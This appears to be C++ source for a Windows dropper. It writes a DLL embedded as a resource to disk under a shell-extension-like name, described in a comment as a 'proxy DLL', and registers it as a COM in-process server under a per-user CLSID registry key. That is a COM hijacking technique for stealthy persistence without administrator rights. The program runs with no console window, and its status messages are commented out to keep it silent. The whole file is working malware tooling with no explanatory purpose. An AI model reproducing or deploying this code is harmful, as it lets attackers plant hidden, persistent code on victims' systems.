#include <windows.h>
#include <iostream>
#include "resource.h"

// Change this to match the exact name your proxy DLL needs to have
const char* TARGET_DLL_NAME = "desktopshellext.dll";

// Hard‑coded CLSID – change to your own GUID
const char* CLSID_GUID = "{8580ca99-925D-4537-959B-B7C9EA45FC01}";

// ------------------------------------------------------------
// 1. Drop the embedded DLL to the current directory
// ------------------------------------------------------------
bool DropEmbeddedDLL() {
    HRSRC hResInfo = FindResourceA(NULL, MAKEINTRESOURCEA(IDR_EMBEDDED_DLL), RT_RCDATA);
    if (!hResInfo) {
        std::cerr << "Failed to find resource. Error: " << GetLastError() << std::endl;
        return false;
    }

    HGLOBAL hResData = LoadResource(NULL, hResInfo);
    if (!hResData) {
        std::cerr << "Failed to load resource. Error: " << GetLastError() << std::endl;
        return false;
    }

    LPVOID pBuffer = LockResource(hResData);
    DWORD dwSize = SizeofResource(NULL, hResInfo);
    if (!pBuffer || dwSize == 0) {
        std::cerr << "Failed to lock resource or size is zero." << std::endl;
        return false;
    }

    HANDLE hFile = CreateFileA(
        TARGET_DLL_NAME,
        GENERIC_WRITE,
        0,
        NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );

    if (hFile == INVALID_HANDLE_VALUE) {
        std::cerr << "Failed to create target file. Error: " << GetLastError() << std::endl;
        return false;
    }

    DWORD dwBytesWritten = 0;
    BOOL bSuccess = WriteFile(hFile, pBuffer, dwSize, &dwBytesWritten, NULL);
    CloseHandle(hFile);

    return bSuccess && (dwBytesWritten == dwSize);
}

// ------------------------------------------------------------
// 2. Register the DLL under HKCU\Software\Classes\CLSID\<GUID>
// ------------------------------------------------------------
bool RegisterCOMServer(const char* dllFullPath) {
    // Build the full registry path for the InprocServer32 key
    std::string regPath = "Software\\Classes\\CLSID\\";
    regPath += CLSID_GUID;
    regPath += "\\InprocServer32";

    HKEY hKey = NULL;
    LONG lResult = RegCreateKeyExA(
        HKEY_CURRENT_USER,
        regPath.c_str(),
        0,
        NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_WRITE,
        NULL,
        &hKey,
        NULL
    );

    if (lResult != ERROR_SUCCESS) {
        std::cerr << "Failed to create/open registry key. Error: " << lResult << std::endl;
        return false;
    }

    // Set the (Default) value to the full DLL path
    lResult = RegSetValueExA(
        hKey,
        NULL,                // NULL means the default value
        0,
        REG_SZ,
        (const BYTE*)dllFullPath,
        (DWORD)(strlen(dllFullPath) + 1)
    );

    if (lResult != ERROR_SUCCESS) {
        std::cerr << "Failed to set default value. Error: " << lResult << std::endl;
        RegCloseKey(hKey);
        return false;
    }

    // Set the ThreadingModel value to "Both"
    const char* threadingModel = "Both";
    lResult = RegSetValueExA(
        hKey,
        "ThreadingModel",
        0,
        REG_SZ,
        (const BYTE*)threadingModel,
        (DWORD)(strlen(threadingModel) + 1)
    );

    if (lResult != ERROR_SUCCESS) {
        std::cerr << "Failed to set ThreadingModel value. Error: " << lResult << std::endl;
        RegCloseKey(hKey);
        return false;
    }

    RegCloseKey(hKey);
    return true;
}

// ------------------------------------------------------------
// 3. Helper to get the full path of the dropped DLL
// ------------------------------------------------------------
std::string GetDLLFullPath() {
    char fullPath[MAX_PATH] = { 0 };
    // GetFullPathNameA converts a relative path to an absolute one
    DWORD length = GetFullPathNameA(TARGET_DLL_NAME, MAX_PATH, fullPath, NULL);
    if (length == 0 || length >= MAX_PATH) {
        return "";
    }
    return std::string(fullPath);
}

// ------------------------------------------------------------
// Main entry point
// ------------------------------------------------------------

// silent execution without console window

// int main() 
int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int)
{
    // std::cout << "Extracting embedded dependency..." << std::endl;

    DropEmbeddedDLL();

    // if (!DropEmbeddedDLL()) {
    //     std::cerr << "Extraction failed." << std::endl;
    //     return 1;
    // }

    // std::cout << "Successfully dropped " << TARGET_DLL_NAME << " into the current directory." << std::endl;

    // Get the absolute path of the DLL we just wrote
    std::string dllPath = GetDLLFullPath();
    // if (dllPath.empty()) {
    //     std::cerr << "Failed to obtain full DLL path." << std::endl;
    //     return 1;
    // }

    //std::cout << "Registering COM server under HKCU for CLSID " << CLSID_GUID << "..." << std::endl;

    RegisterCOMServer(dllPath.c_str());

    // if (!RegisterCOMServer(dllPath.c_str())) {
    //     std::cerr << "COM registration failed." << std::endl;
    //     return 1;
    // }

    // std::cout << "COM server registered successfully." << std::endl;
    return 0;
}